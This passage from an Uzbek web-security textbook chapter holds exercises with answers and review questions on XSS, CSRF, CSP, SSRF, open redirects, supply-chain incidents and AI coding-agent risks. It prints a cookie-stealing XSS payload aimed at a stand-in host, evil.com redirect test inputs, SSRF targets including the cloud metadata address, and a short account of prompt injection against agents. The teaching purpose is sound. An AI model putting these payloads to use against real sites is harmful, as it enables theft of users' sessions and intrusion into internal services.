- **Trusted Types** 2026-yil fevralidan hamma asosiy brauzerlarda.
- **`setHTML`** — Firefox 148 va Chrome/Edge 146 da; Safari’da hali yo‘q.
- **npm 12** (2026-yil iyul): o‘rnatish skriptlari, git va URL paketlari odatda o‘chiq. Eski turdagi tokenlar 2025-yil dekabrda bekor qilingan.
- **pnpm 11–12**: `minimumReleaseAge` odatda yoqilgan.
- **React 19.3** Trusted Types bilan ishlaydi. **Nuxt 4.6** da shifrlangan sessiya — `useSession`.
- **AI vositalari sozlamalari** 2026-yil apreldan beri zararli paketlarning doimiy nishoni.
:::

## Mashqlar

:::: ex oson | Hujum turini aniqlang
Qaysi hujum turi:

1. izohda `<img src=x onerror=fetch('//e.com?c='+document.cookie)>`
2. `evil.com` dagi yashirin forma `app.uz/api/tasks/1` ga DELETE yuboradi
3. saytingiz shaffof iframe ichida ochilib, “O‘chirish” tugmasi ustiga “Sovg‘a olish” yozuvi qo‘yilgan
4. `/login?next=https://app-uz.com`
::: ans
1) Stored XSS. 2) CSRF. 3) Clickjacking. 4) Open redirect (fishing uchun).
:::
::::

:::: ex oson | Token qayerda
Jamoa JWT’ni `localStorage` da saqlaydi va har so‘rovga `Authorization` header qo‘shadi. Asosiy xavf nima va qanday arxitekturaga o‘tishni tavsiya qilasiz?
::: ans
Har qanday XSS (shu jumladan zararli npm paket yoki uchinchi tomon skripti) token’ni o‘qib, uni tashqariga yuboradi — hujumchi foydalanuvchi sifatida sahifa yopilgandan keyin ham ishlaydi. Tavsiya: BFF — Nuxt server token’ni saqlaydi, brauzerda faqat `__Host-session` (`HttpOnly; Secure; SameSite=Lax`) cookie; CSRF uchun `Sec-Fetch-Site`/`Origin` tekshiruvi.
:::
::::

:::: ex o‘rta | Xavfsiz Markdown
Vazifa izohlari Markdown’da yoziladi va `v-html` bilan ko‘rsatiladi. SSR ham ishlatiladi. Xavfsiz render funksiyasini yozing va qaysi teglar/atributlar taqiqlanishini asoslang.
::: ans
`isomorphic-dompurify` (SSR’da ham ishlaydi) + `marked`: `DOMPurify.sanitize(marked.parse(md, { async: false }), { USE_PROFILES: { html: true }, FORBID_TAGS: ['style', 'form'], FORBID_ATTR: ['style'] })`. `style` — CSS orqali UI’ni soxtalashtirish va ma’lumot sizdirish; `form` — soxta login formalari; SVG/MathML profillari o‘chiq — mXSS yuzasini kamaytiradi. Havolalarga `rel="noopener noreferrer"` qo‘shish uchun DOMPurify hook’i.
:::
::::

:::: ex o‘rta | CSP’ni tahlil qiling
`Content-Security-Policy: script-src 'self' 'unsafe-inline' https:; object-src *` — bu siyosatning muammolarini toping va tuzatilgan variantini yozing.
::: ans
`'unsafe-inline'` — inline skript va `onerror=` ishlaydi, XSS himoyasi yo‘q; `https:` — istalgan HTTPS saytdan skript; `object-src *` — plagin orqali skript; `base-uri`, `frame-ancestors` yo‘q. Tuzatilgan: `default-src 'self'; script-src 'nonce-{random}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'` — avval Report-Only rejimda.
:::
::::

:::: ex o‘rta | CSRF middleware
Nitro uchun middleware yozing: holat o‘zgartiruvchi so‘rovlarda `Sec-Fetch-Site` faqat `same-origin` bo‘lsin, header bo‘lmasa `Origin` sayt manziliga teng bo‘lsin. Webhook endpoint’i (`/api/webhooks/*`) bundan istisno — nega va u qanday himoyalanadi?
::: ans
Kod — bobdagi `server/middleware/csrf.ts`, boshiga `if (event.path.startsWith('/api/webhooks/')) return` qo‘shiladi. Webhook’ni boshqa server (to‘lov tizimi) yuboradi — cookie va brauzer headerlari yo‘q, CSRF ma’nosiz. Uning himoyasi: provayder imzosini (HMAC header) tekshirish, timestamp bilan replay’ni bloklash, IP allowlist (bo‘lsa).
:::
::::

:::: ex qiyin | Open redirect
`safeRedirect` funksiyasi uchun 8 ta test holatini yozing (ruxsat etiladigan va rad etiladigan), jumladan `"/\\evil.com"`, `"//evil.com"`, `"javascript:alert(1)"`, `"/app?x=//evil.com"`.
::: ans
Ruxsat: `/app` → `/app`; `/app/tasks?status=todo` → o‘zi; `/app?x=//evil.com` → o‘zi (yo‘l o‘z saytimizda, query zararsiz). Rad (`fallback`): `//evil.com`, `/\\evil.com` (ba’zi brauzerlar `\` ni `/` deb tushunadi), `https://evil.com`, `javascript:alert(1)`, `undefined`/raqam/massiv. Vitest’da `it.each` bilan.
:::
::::

:::: ex o‘rta | Payload sizishi
`pages/profile/[id].vue` da `const { data } = await useFetch(`/api/users/${id}`)` — API to‘liq user yozuvini qaytaradi (`passwordHash`, `email`, `phone`, `role`). Sahifa faqat ism va avatarni ko‘rsatadi. Qanday muammo bor va uni ikki qatlamda tuzating.
::: ans
Butun obyekt SSR payload’iga (`__NUXT_DATA__`) yoziladi — sahifa kodini ko‘rgan har kim (va keshlangan bo‘lsa — boshqa foydalanuvchilar) maxfiy maydonlarni ko‘radi. 1) Server: ommaviy profil endpoint’i faqat `{ id, name, avatarUrl }` DTO qaytaradi. 2) Klient: `useFetch(..., { pick: ['name', 'avatarUrl'] })`. Asosiy tuzatish — serverda; `pick` qo‘shimcha.
:::
::::

:::: ex o‘rta | SSRF
“Havola oldindan ko‘rish” funksiyasi: server foydalanuvchi bergan URL’ni yuklab, `<title>` ni qaytaradi. Hujumchi qanday URL’lar bilan nimaga erisha oladi va himoya choralarini sanab bering.
::: ans
`http://169.254.169.254/latest/meta-data/` — bulut kalitlari; `http://localhost:6379` — ichki xizmatlar; `http://10.0.0.5/admin`; DNS rebinding; redirect orqali ichki manzilga. Himoya: faqat `https:`, ommaviy domenlar (yoki allowlist), DNS’ni resolve qilib ichki/loopback/link-local IP’larni rad etish, redirect’larni kuzatmaslik yoki har redirect’ni qayta tekshirish, timeout va javob hajmi cheklovi, alohida tarmoq segmentida ishlatish.
:::
::::

:::: ex qiyin | Supply chain hodisasi
Ertalab xabar: siz ishlatadigan `@acme/date-utils` paketining zararli versiyasi kecha 3 soat davomida npm’da bo‘lgan, `preinstall` orqali token’larni o‘g‘irlagan. Jamoangiz uchun birinchi 24 soatlik harakat rejasini yozing.
::: ans
1) Ta’sirni aniqlash: lockfile’lar, CI log’lari, dasturchilar `pnpm install` qilgan vaqt — zararli versiya o‘rnatilganmi? `minimumReleaseAge` va o‘chiq install skriptlar bo‘lsa, ehtimol himoyalangan. 2) Agar o‘rnatilgan bo‘lsa: o‘sha mashina va runner’lardagi barcha sirlarni almashtirish — npm, GitHub, bulut, SSH, `.env`, AI vosita konfiguratsiyasidagi kalitlar. 3) GitHub’da ruxsatsiz repo, workflow, deploy kalitlarini tekshirish. 4) Versiyani bloklash (`overrides`/`pnpm.overrides`), toza muhitda qayta build. 5) Advisory’dagi IOC’lar (domenlar) bo‘yicha tarmoq log’larini tekshirish. 6) Hodisa hisobotini yozish va jarayonni yangilash.
:::
::::

:::: ex o‘rta | AI agent siyosati
Jamoa AI coding agentidan keng foydalanadi. 6 banddan iborat xavfsizlik siyosatini yozing.
::: ans
1) Agent buyruq bajarish va paket o‘rnatishni faqat tasdiq bilan qiladi; ishonchsiz repo’da avtomatik rejim o‘chiq. 2) Har yangi bog‘liqlik qo‘lda tekshiriladi (mavjudligi, yoshi, maintainer, yuklashlar) — slopsquatting’ga qarshi. 3) Agent muhitida production sirlari yo‘q; kalitlar secret manager’da, minimal huquq bilan. 4) `.claude/`, `.vscode/`, `.github/`, MCP konfiguratsiyalari CODEOWNERS va code review ostida. 5) Agent yozgan kod oddiy kod kabi review qilinadi: avtorizatsiya, `v-html`, sirlar. 6) Supply chain hodisasida AI vosita kalitlari ham almashtiriladigan ro‘yxatga kiritilgan.
:::
::::

:::: ex qiyin | Avtorizatsiya testi
`PATCH /api/tasks/:id` endpoint’i uchun IDOR (boshqa tashkilot vazifasini o‘zgartirish) bo‘lmasligini tekshiradigan test stsenariylarini yozing.
::: ans
1) Login yo‘q → 401. 2) A tashkilot foydalanuvchisi B tashkilot vazifasini o‘zgartiradi → 404 (yoki 403; mavjudligini oshkor qilmaslik uchun 404 afzal). 3) A tashkilotidagi `viewer` roli → 403. 4) O‘z vazifasini o‘zgartirish → 200. 5) Body’da `projectId` yoki `organizationId` ni o‘zgartirishga urinish → e’tiborsiz qoldiriladi yoki 400 (mass assignment). 6) Eskirgan `version` → 409. Testlar — integratsion (`@nuxt/test-utils` yoki backend e2e), 10-bob.
:::
::::

:::: ex oson | Headerlarni tekshirish
Saytingizning javob headerlarini qanday tekshirasiz? Kamida uchta usulni ayting va qaysi headerlar bo‘lishi shartligini sanang.
::: ans
DevTools → Network → hujjat so‘rovi → Response Headers; `curl -I https://app.uz`; securityheaders.com yoki Mozilla Observatory; Playwright testida `response.headers()` ni tekshirish. Shart: CSP, HSTS, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `frame-ancestors`/`X-Frame-Options`, `Permissions-Policy`; shaxsiy sahifalarda `Cache-Control: private, no-store`.
:::
::::

::: q
1. XSS’ning uch turi qanday farq qiladi va har biriga misol keltiring.
   = - **Stored** — zararli matn bazaga saqlanadi va boshqalarga ko‘rsatiladi: vazifa izohida `<img src=x onerror=…>` va `v-html`.
   - **Reflected** — URL parametri javobga escape’siz qaytadi: `/search?q=<script>…`.
   - **DOM-based** — serversiz, brauzer kodining o‘zi ishonchsiz manbani xavfli joyga yozadi: `location.hash` → `innerHTML`.

   Birinchisi eng xavfli: bitta yozuv sahifani ochgan **hammaga** ta’sir qiladi. [Simulyatsiya](#lab-xss)
2. CSP’dagi nonce va `strict-dynamic` qanday ishlaydi? Nega `'unsafe-inline'` xavfli?
   = **Nonce** — har javobda yangi tasodifiy qiymat: faqat `nonce` atributi mos kelgan skript ishlaydi, shuning uchun hujumchi qo‘shgan `<script>` bajarilmaydi. `strict-dynamic` ishonchli skript o‘zi yuklagan skriptlarga ham ruxsat beradi — domenlar ro‘yxatini yuritish shart emas. `'unsafe-inline'` esa **har qanday** inline skript va `onclick` ni ochadi, ya’ni XSS’ni aynan CSP to‘xtatishi kerak bo‘lgan joyda o‘tkazib yuboradi.
3. Trusted Types qaysi muammoni hal qiladi?
   = DOM XSS’ni: `innerHTML` kabi xavfli joylarga oddiy satr yozish taqiqlanadi, faqat siyosat (policy) orqali tozalangan maxsus tipdagi qiymat qabul qilinadi. Butun kod bo‘ylab yuzta joyni tekshirish o‘rniga bitta tozalash funksiyasini tekshirasiz. CSP header’idagi `require-trusted-types-for 'script'` bilan yoqiladi.
4. SameSite cookie CSRF’ni qanday to‘xtatadi va qaysi holatlarda qo‘shimcha himoya kerak?
   = `SameSite=Lax` bo‘lsa, boshqa saytdan yuborilgan POST yoki `fetch` ga cookie qo‘shilmaydi — so‘rov “kirmagan” holatda keladi. Qo‘shimcha himoya kerak: `SameSite=None` ishlatilsa; GET so‘rov holatni o‘zgartirsa (`Lax` havola orqali o‘tishda cookie yuboradi); ishonchsiz subdomen bo‘lsa, chunki u “bir xil sayt” hisoblanadi. Unda `Origin` / `Sec-Fetch-Site` tekshiruvi yoki CSRF token qo‘shiladi. [Simulyatsiya](#lab-csrf)
5. Nega token’ni `localStorage` da saqlash tavsiya etilmaydi? BFF bu muammoni qanday hal qiladi?
   = Uni sahifadagi har qanday skript o‘qiydi: bitta XSS yoki buzilgan npm paket tokenni o‘g‘irlab, hujumchi o‘z kompyuteridan foydalanaveradi. BFF’da token serverda qoladi, brauzerda faqat `HttpOnly; Secure; SameSite` sessiya cookie’si bo‘ladi — skript uni o‘qiy olmaydi. XSS baribir foydalanuvchi nomidan so‘rov yubora oladi, lekin hisobni olib keta olmaydi.
6. SSR qaysi yangi xavflarni olib keladi?
   = Endi kod serverda ham bajariladi: so‘rovlararo holat aralashuvi (modul darajasidagi `ref`), sirlarning payload’ga tushishi, foydalanuvchi bergan URL’ga server so‘rovi (SSRF), shaxsiy sahifaning umumiy keshga tushishi va framework’ning server qismidagi zaifliklar — React2Shell (CVE-2025-55182) kabi masofadan kod bajarish. Shuning uchun framework yangilanishini kechiktirmaslik SPA’dagidan muhimroq.
7. Supply chain hujumlariga qarshi eng arzon uchta chora qaysi?
   = 1. **Kechiktirish** — `minimumReleaseAge` 1–3 kun: zararli versiyalar odatda shu vaqt ichida topiladi.
   2. **Install skriptlarini o‘chirish**, faqat ishonchli paketlarga ruxsat berish.
   3. **Lockfile va `--frozen-lockfile`** — CI’da tekshirilmagan versiya kirib qolmaydi.

   Uchalasi ham bir marta sozlanadi va deyarli bepul.
8. AI coding agentlari qanday hujum yo‘liga aylanishi mumkin?
   = README, issue yoki kod izohidagi yashirin ko‘rsatma agentni buyruq bajarishga undaydi (**prompt injection**). Model to‘qib chiqargan paket nomini hujumchi ro‘yxatdan o‘tkazib qo‘yadi (**slopsquatting**). Stealer’lar agent sozlamalaridagi kalitlarni o‘g‘irlaydi. Zararli PR `.claude/` yoki `.vscode/` fayllarini o‘zgartiradi. Himoya: buyruq va o‘rnatishga tasdiq, kalitlarni konfiguratsiyada saqlamaslik, agent fayllarini ham review qilish.
:::

::: src
- [OWASP Top 10:2025](https://owasp.org/Top10/2025/0x00_2025-Introduction/)
- [OWASP: Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP: CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [web.dev: Mitigate XSS with a strict CSP](https://web.dev/articles/strict-csp)
- [MDN: Trusted Types API](https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API)
- [web.dev: Baseline digest — February 2026](https://web.dev/blog/baseline-digest-feb-2026)
- [Mozilla Hacks: setHTML in Firefox 148 (2026-02)](https://hacks.mozilla.org/2026/02/goodbye-innerhtml-hello-sethtml-stronger-xss-protection-in-firefox-148/)
- [Web features explorer: Sanitizer API](https://web-platform-dx.github.io/web-features-explorer/features/sanitizer/)
- [DOMPurify](https://github.com/cure53/DOMPurify)
- [nuxt-security: Configuration](https://nuxt-security.vercel.app/getting-started/configuration)
- [React: Critical Security Vulnerability in React Server Components (2025-12-03)](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [Unit 42: Monitoring npm supply chain attacks (2026-07)](https://unit42.paloaltonetworks.com/monitoring-npm-supply-chain-attacks/)
- [Nuxt security advisories](https://github.com/nuxt/nuxt/security/advisories)
- [MDN: Using HTTP cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies)
:::
